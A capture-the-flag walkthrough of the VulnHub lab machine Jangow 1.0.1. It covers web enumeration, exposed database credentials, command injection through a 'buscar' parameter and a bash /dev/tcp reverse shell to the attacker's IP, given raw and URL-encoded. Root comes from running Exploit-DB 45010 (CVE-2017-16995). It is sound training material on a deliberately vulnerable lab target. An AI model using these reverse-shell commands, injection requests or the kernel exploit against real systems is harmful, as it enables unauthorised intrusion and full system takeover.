# Jangow: 1.0.1 — CTF Walkthrough

> **Platform:** VulnHub  
> **Target:** Jangow: 1.0.1  
> **Difficulty:** Easy  
> **Key Topics:** Network Enumeration, Web Enumeration, Credential Discovery, Remote Code Execution, FTP, Linux Privilege Escalation  
> **Objective:** Gain initial access to the target system, escalate privileges to `root`, and retrieve the final flag.

---

## Table of Contents

1. [Reconnaissance](#1-reconnaissance)
   - 1.1 Target Discovery
   - 1.2 Port Scanning and Service Enumeration
2. [Web Enumeration](#2-web-enumeration)
   - 2.1 Web Directory Enumeration
   - 2.2 Web Application Analysis
   - 2.3 Remote Code Execution Discovery
   - 2.4 Reverse Shell Testing
3. [Credential Discovery and System Analysis](#3-credential-discovery-and-system-analysis)
   - 3.1 Configuration File Analysis
   - 3.2 FTP Authentication Testing
   - 3.3 Kernel Version Identification
   - 3.4 Potential Kernel Vulnerability Discovery
4. [Initial Access](#4-initial-access)
   - 4.1 Checking Kali Linux Port Accessibility
   - 4.2 Obtaining a Reverse Shell
   - 4.3 Switching to the `jangow01` User
   - 4.4 Retrieving the User Flag
5. [Privilege Escalation](#5-privilege-escalation)
   - 5.1 Kernel Configuration Analysis
   - 5.2 Exploit Preparation
   - 5.3 Bypassing Special Character Input Issues
   - 5.4 Obtaining Root Access
6. [Retrieving the Root Flag](#6-retrieving-the-root-flag)
7. [Attack Chain Summary](#7-attack-chain-summary)
8. [Demonstrated Skills and Tools](#8-demonstrated-skills-and-tools)
9. [Conclusion](#9-conclusion)

---

## 1. Reconnaissance

### 1.1 Target Discovery

To identify active devices on the local virtual network, we use the `netdiscover` utility.

```bash
sudo netdiscover -r 192.168.56.0/24
```

**Result:**

The target machine was identified at the following IP address:

```text
Target IP: 192.168.56.118
```

> **Note:** The IP addresses of the attacking and target machines may vary depending on the virtual network configuration. In this scenario, Kali Linux uses `192.168.56.108`, while the target machine uses `192.168.56.118`. Verify Kali's actual IP address before reproducing the commands.

### 1.2 Port Scanning and Service Enumeration

To identify open TCP ports, determine service versions, and run standard NSE scripts, we perform a full Nmap scan.

```bash
sudo nmap -sC -sV -p- 192.168.56.118
```

![Nmap scan results](./src/nmap.png)

**Scan results:**

```text
21/tcp open  ftp     vsftpd 3.0.3
80/tcp open  http    Apache httpd 2.4.18
|_http-server-header: Apache/2.4.18 (Ubuntu)
| http-ls: Volume /
| SIZE  TIME              FILENAME
| -     2021-06-10 18:05  site/
|_
|_http-title: Index of /
MAC Address: 08:00:27:82:98:DF (Oracle VirtualBox virtual NIC)
Service Info: Host: 127.0.0.1; OS: Unix
```

**Analysis:**

Two open TCP ports were identified:

- `21/tcp` — FTP service, vsftpd 3.0.3.
- `80/tcp` — HTTP service, Apache 2.4.18 running on Ubuntu.

Nmap also identified an accessible `site/` directory in the web server's root directory.

The presence of FTP and HTTP defines two main areas for further investigation: examining the web application and testing FTP authentication.

---

## 2. Web Enumeration

### 2.1 Web Directory Enumeration

To discover accessible web directories and files, we use `gobuster`.

```bash
gobuster dir -u http://192.168.56.118/ -w /usr/share/wordlists/dirb/common.txt
```

**Result:** the following directories were discovered:

```text
/.backup
/site
```

![Gobuster results](./src/gobuster.png)

Let's examine the discovered `.backup` resource.

![.backup contents](./src/backup.png)

**Result:** the discovered file contains database connection credentials:

```php
$servername = "localhost";
$database = "jangow01";
$username = "jangow01";
$password = "abygurl69";
```

The discovered credentials will be saved for further testing.

Next, we examine the contents of the `/site` directory.

```bash
dirb http://192.168.56.118:80/site/
```

**Result:**

```text
DIRECTORY: http://192.168.56.118:80/site/assets/
==> DIRECTORY: http://192.168.56.118:80/site/css/
+ http://192.168.56.118:80/site/index.html (CODE:200|SIZE:10190)
==> DIRECTORY: http://192.168.56.118:80/site/js/
==> DIRECTORY: http://192.168.56.118:80/site/wordpress/
```

The scan also revealed accessible web resources and directories. However, discovering a directory does not necessarily mean that Directory Listing is enabled; this must be verified separately.

The `/site/wordpress/` directory is particularly interesting. To investigate it further, we run `dirb` with additional file extensions:

```bash
dirb http://192.168.56.118/site/wordpress/ -X .txt,.js,.php
```

![WordPress file discovery results](./src/dirbconfigfound.png)

### 2.2 Web Application Analysis

While examining the `/site` homepage, we identified a suspicious link in the page header containing a parameter that may be used to pass additional values.

![Main page](./src/mainpage.png)

Let's follow the discovered `/burca` link and examine its functionality.

![burca page](./src/buscarempty.png)

During the investigation, we focus on the `buscar` parameter, which is passed to the web application. Its input handling will be tested for potential system command execution.

### 2.3 Remote Code Execution Discovery

We test whether the web application allows system commands to be executed through the `buscar` parameter.

For this purpose, we submit the following command:

```text
id
```

![Executing the id command](./src/id.png)

**Result:**

The server returned:

```text
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

This response confirms that system commands can be executed under the web server account `www-data`.

Therefore, a **Remote Code Execution (RCE)** vulnerability has been identified in the web application.

It is important to note that command execution takes place in the context of the web server account, not the privileged `root` user.

### 2.4 Reverse Shell Testing

To obtain an interactive shell, we test the possibility of establishing a Reverse Shell.

As a reference, we use the [PentestMonkey Reverse Shell Cheat Sheet](https://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet).

![Reverse Shell example](./src/revshell.png)

On Kali Linux, start a listener on port `4444`:

```bash
nc -lvnp 4444
```

Then attempt to pass the following Reverse Shell command through the web interface:

```bash
bash -c 'bash -i >& /dev/tcp/192.168.56.108/4444 0>&1'
```

**Result:**

The web server returns an empty page, but no reverse connection is established.

Therefore, obtaining an interactive shell through this Reverse Shell attempt was unsuccessful. However, the ability to execute individual commands through the HTTP interface has been confirmed.

---

## 3. Credential Discovery and System Analysis

### 3.1 Configuration File Analysis

Let's return to the previously discovered `/site/wordpress/` directory.

During the web application investigation, a configuration file named `config.php` was discovered. It contains database connection parameters.

![config.php file](./src/desafio02.png)

![config.php contents](./src/configphp.png)

**Result:** another set of credentials was discovered:

```php
$servername = "localhost";
$database = "desafio02";
$username = "desafio02";
$password = "abygurl69";
```

Thus, two sets of credentials have been identified:

| Database | Username | Password |
|---|---|---|
| `jangow01` | `jangow01` | `abygurl69` |
| `desafio02` | `desafio02` | `abygurl69` |

The same password is used for different accounts, which may indicate credential reuse. We will test whether these credentials can also be used to access other services.

### 3.2 FTP Authentication Testing

First, we test FTP authentication using the `desafio02` credentials.

```bash
ftp 192.168.56.118
```

Login credentials:

```text
login: desafio02
password: abygurl69
```

**Result:** authentication failed.

```text
Login failed
```

Next, we test the `jangow01` credentials discovered in the `.backup` file.

```bash
ftp 192.168.56.118
```

Login credentials:

```text
login: jangow01
password: abygurl69
```

**Result:** authentication successful.

![Successful FTP connection](./src/ftp.png)

The `jangow01` credentials therefore provide access to the FTP server.

> **Note:** Successful FTP authentication confirms access to the file service, but does not by itself provide an interactive command shell.

### 3.3 Operating System and Kernel Version Identification

To identify the Linux kernel version, we use the previously discovered command execution mechanism in the web application.

Execute:

```bash
uname -a
```

![uname -a results](./src/uname-a.png)

**Identified system information:**

```text
Operating System: Ubuntu 16.04
Kernel: 4.4.0-31-generic
Architecture: x86_64
```

This information is important for identifying potential local Linux kernel vulnerabilities.

### 3.4 Potential Kernel Vulnerability Discovery

Based on the identified kernel version, we search for relevant exploits in the [Exploit-DB database](https://www.exploit-db.com/exploits/45010).

![Exploit-DB](./src/exploitdb.png)

A PoC with the following characteristics was identified:

```text
EDB-ID: 45010
CVE: CVE-2017-16995
Description: Linux Kernel < 4.13.9 (Ubuntu 16.04 / Fedora 27) - Local Privilege Escalation
```

The discovered exploit is associated with a local vulnerability in the Linux kernel's eBPF mechanism. It results from a sign-extension handling issue in the BPF verifier and, under certain conditions, may allow an unprivileged local user to obtain root privileges.

The PoC documentation lists Ubuntu 16.04 with kernel `4.4.0-31-generic` among the tested configurations.

This matches the kernel version identified on the target system and makes the exploit a potentially suitable candidate. Actual exploitability will be confirmed during testing on the target machine.

---

## 4. Initial Access

### 4.1 Checking Kali Linux Port Accessibility

The initial attempt to obtain a Reverse Shell on port `4444` was unsuccessful. Therefore, we check which TCP ports on Kali Linux are reachable from the target machine.

In this test, `curl` is executed on the target machine through the discovered RCE, and the connection is initiated toward Kali Linux.

Use the following loop:

```bash
for p in 22 25 53 80 443 8080; do
    echo "== TCP port $p =="

    curl -s -G 'http://192.168.56.118/site/busque.php' \
        --data-urlencode "buscar=curl -v --connect-timeout 2 http://192.168.56.108:$p/ 2>&1" \
        | grep -E "Connected to|timed out|Connection refused|Failed to connect"
done
```

**Command breakdown:**

- `for p in ...` — iterates through the specified TCP ports.
- `$p` — substitutes the current port number.
- `--data-urlencode` — correctly URL-encodes the `buscar` parameter.
- `curl -v` — displays connection diagnostic information.
- `--connect-timeout 2` — limits the connection establishment time to two seconds.
- `grep` — filters the output to show successful or failed connection messages.

> **Important:** This test checks TCP connectivity. DNS (`53`) and NTP (`123`) commonly use UDP, so their availability cannot be established using this method.

**Result:** according to the test results, port `443` was reachable from the target machine to Kali Linux.

This allows us to use it to receive the reverse connection.

### 4.2 Obtaining a Reverse Shell

On Kali Linux, start a Netcat listener on port `443`:

```bash
nc -lvnp 443
```

Prepare the Reverse Shell command:

```bash
bash -c 'bash -i >& /dev/tcp/192.168.56.108/443 0>&1'
```

Since the command is passed through an HTTP GET parameter, special characters must be properly encoded.

Perform URL encoding using Python:

```bash
python3 -c 'import urllib.parse; print(urllib.parse.quote("""bash -c "bash -i >& /dev/tcp/192.168.56.108/443 0>&1" """.strip(), safe=""))'
```

The encoded value is:

```text
bash%20-c%20%22bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F192.168.56.108%2F443%200%3E%261%22
```

The resulting value can be passed directly through the URL:

```text
http://192.168.56.118/site/busque.php?buscar=bash%20-c%20%22bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F192.168.56.108%2F443%200%3E%261%22
```

Alternatively, we can construct the request using `curl`:

```bash
curl -G 'http://192.168.56.118/site/busque.php' \
    --data-urlencode 'buscar=bash -c "bash -i >& /dev/tcp/192.168.56.108/443 0>&1"'
```

Check the listener:

![Netcat listener on port 443](./src/ncat.png)

**Result:** a reverse connection from the target machine to Kali Linux was successfully established.

An interactive shell running in the context of the web server account `www-data` has been obtained.

### 4.3 Switching to the `jangow01` User

For more convenient interaction with the obtained shell, upgrade it to a fully interactive TTY:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Using the previously discovered credentials, attempt to switch to the local `jangow01` account:

```bash
su - jangow01
```

Enter the password:

```text
abygurl69
```

![Switching to the jangow01 user](./src/sujangow.png)

**Result:** a shell running as the `jangow01` user has been obtained.

After logging in, inspect the contents of the home directory and check for the previously uploaded exploit.

```bash
ls -la
```

![Checking files in the home directory](./src/lslaJangow01.png)

The `45010.c` file, previously uploaded through FTP, was found in the home directory.

This confirms that the file was successfully transferred to the target machine.

### 4.4 Retrieving the User Flag

The `user.txt` file was also found in the home directory.

Display its contents:

```bash
cat user.txt
```

![user.txt contents](./src/usertxt.png)

**Result:** the first flag — the User Flag — has been retrieved.

At this stage, we have a local shell running as `jangow01`, allowing us to proceed with privilege escalation analysis.

---

## 5. Privilege Escalation

### 5.1 Kernel Configuration Analysis

To verify eBPF availability, we examine the kernel configuration parameters.

The following parameters were checked:

```text
CONFIG_BPF=y
CONFIG_BPF_SYSCALL=y
CONFIG_BPF_JIT=y
CONFIG_BPF_EVENTS=y
```

We also check the following system parameter:

```bash
cat /proc/sys/kernel/unprivileged_bpf_disabled
```

The returned value:

```text
0
```

This indicates that the restriction on unprivileged BPF usage through this system parameter is not enabled.

**Analysis:**

The results indicate that BPF support is present in the kernel configuration and that the corresponding restriction through `unprivileged_bpf_disabled` is not active.

However, these parameters alone do not prove that CVE-2017-16995 is exploitable. The installed security patches, kernel version, and other system restrictions must also be considered.

### 5.2 Exploit Preparation

For further testing, we use the discovered `45010.c` PoC, which was uploaded to the `jangow01` home directory through FTP.

![Uploading the exploit through FTP](./src/putExploit.png)

Verify that the file is present:

```bash
ls -la 45010.c
```

![Checking the 45010.c file](./src/lslaJangow01.png)

**Result:** the `45010.c` file is present in the user's home directory.

Additionally, verify the installed kernel package information:

```text
linux-image-4.4.0-31-generic
Version: 4.4.0-31.50
Architecture: amd64
```

This information matches the environment for which the PoC author reported compatibility.

Compile the exploit and make it executable:

```bash
gcc 45010.c -o exploit
chmod +x exploit
```

### 5.3 Bypassing Special Character Input Issues

While working with the Jangow console, an issue occurred when entering special characters `/` and `\`.

Changing the keyboard layout did not resolve the problem. To work around this limitation, we used `awk` to generate the `/` character using its decimal ASCII code — `47`.

Create a variable containing the required character:

```bash
S=$(awk 'BEGIN{printf "%c",47}')
```

![Bypassing the special character input issue](./src/slashProblem.png)

This method allows us to generate the required character without entering it directly through the keyboard.

### 5.4 Obtaining Root Access

Run the compiled exploit:

```bash
."${S}exploit"
```

After variable substitution, the command becomes:

```bash
./exploit
```

**Result:** a shell with superuser privileges was obtained.

![Verifying root access](./src/rootaccess.png)

Verify the current execution context:

```bash
id
whoami
```

The expected output after successful privilege escalation is:

```text
uid=0(root) gid=0(root)
root
```

Root access to the target system has therefore been obtained through a local Linux kernel vulnerability.

> **Note:** This privilege escalation vector is associated with CVE-2017-16995. It should not be confused with privilege escalation through sudo permissions or SUID binaries.

---

## 6. Retrieving the Root Flag

After obtaining root access, navigate to the superuser's home directory.

Target file:

```text
/root/proof.txt
```

Display its contents:

```bash
cat /root/proof.txt
```

![proof.txt contents](./src/prooftxt.png)

**Result:** the final `proof.txt` flag has been retrieved, confirming successful completion of the machine and root access.

---

## 7. Attack Chain Summary

**Key compromise path:**

1. **Reconnaissance:** identifying the target machine using `netdiscover`.
2. **Port Scanning:** discovering FTP and HTTP services using Nmap.
3. **Web Enumeration:** discovering web directories and files using Gobuster and Dirb.
4. **Credential Discovery:** finding credentials in `.backup` and the `config.php` configuration file.
5. **Remote Code Execution:** identifying the ability to execute commands as `www-data` through the web application.
6. **Credential Reuse:** successfully authenticating to FTP using the `jangow01` credentials.
7. **Initial Access:** obtaining a Reverse Shell as `www-data` and switching to the local `jangow01` user.
8. **User Flag:** retrieving the first flag.
9. **Vulnerability Analysis:** identifying a potentially vulnerable Linux kernel and examining eBPF support.
10. **Privilege Escalation:** using a PoC associated with CVE-2017-16995.
11. **Root Access:** obtaining superuser privileges.
12. **Root Flag:** retrieving the final `proof.txt` flag.

---

## 8. Demonstrated Skills and Tools

### 8.1 Demonstrated Skills

- Network Discovery and Network Enumeration.
- TCP Port Scanning and Service Enumeration.
- Web Directory Enumeration.
- Web Application and Configuration File Analysis.
- Remote Code Execution Discovery.
- Credential Discovery and Credential Reuse.
- FTP Enumeration and Authentication Testing.
- Reverse Shell Establishment.
- Linux System Enumeration.
- Linux Kernel Version Analysis.
- eBPF Configuration Analysis.
- Linux Privilege Escalation.
- Local Kernel Vulnerability Analysis and Exploitation.

### 8.2 Tools Used

| Tool | Purpose |
|---|---|
| netdiscover | Discovering active hosts on the local network |
| Nmap | Port scanning and service identification |
| Gobuster | Web directory enumeration |
| Dirb | Directory and file discovery |
| curl | HTTP requests and network connectivity testing |
| Netcat | Setting up a listener for the Reverse Shell |
| FTP Client | FTP authentication testing and file transfer |
| Python | URL encoding and TTY handling |
| Exploit-DB | Searching for known exploits |
| GCC | Compiling C code |
| awk | Generating special characters |
| Linux Shell | Command execution and system diagnostics |

---

## 9. Conclusion

During the Jangow: 1.0.1 challenge, we investigated a complete Linux system compromise chain involving network reconnaissance, web application analysis, credential discovery, initial access, and privilege escalation.

The main stages of the compromise included:

- Identifying available network services and web directories.
- Discovering configuration files containing sensitive credentials.
- Identifying a Remote Code Execution vulnerability in the web application.
- Reusing credentials to access FTP and the local user account.
- Obtaining a Reverse Shell through an accessible TCP port.
- Identifying the potential Linux kernel vulnerability CVE-2017-16995.
- Obtaining root access through a local privilege escalation mechanism.

### Key Security Takeaways

- Configuration files containing credentials should not be accessible through the web server.
- Passwords should not be reused across different accounts and services.
- Web application input parameters must undergo proper validation and secure processing.
- Kernel updates and security patches must be installed in a timely manner.
- Unprivileged users' ability to access potentially dangerous kernel mechanisms should be restricted where appropriate.

---

**Platform:** VulnHub  
**Machine:** Jangow: 1.0.1  
**Status:** Completed  
**Result:** Root Access Obtained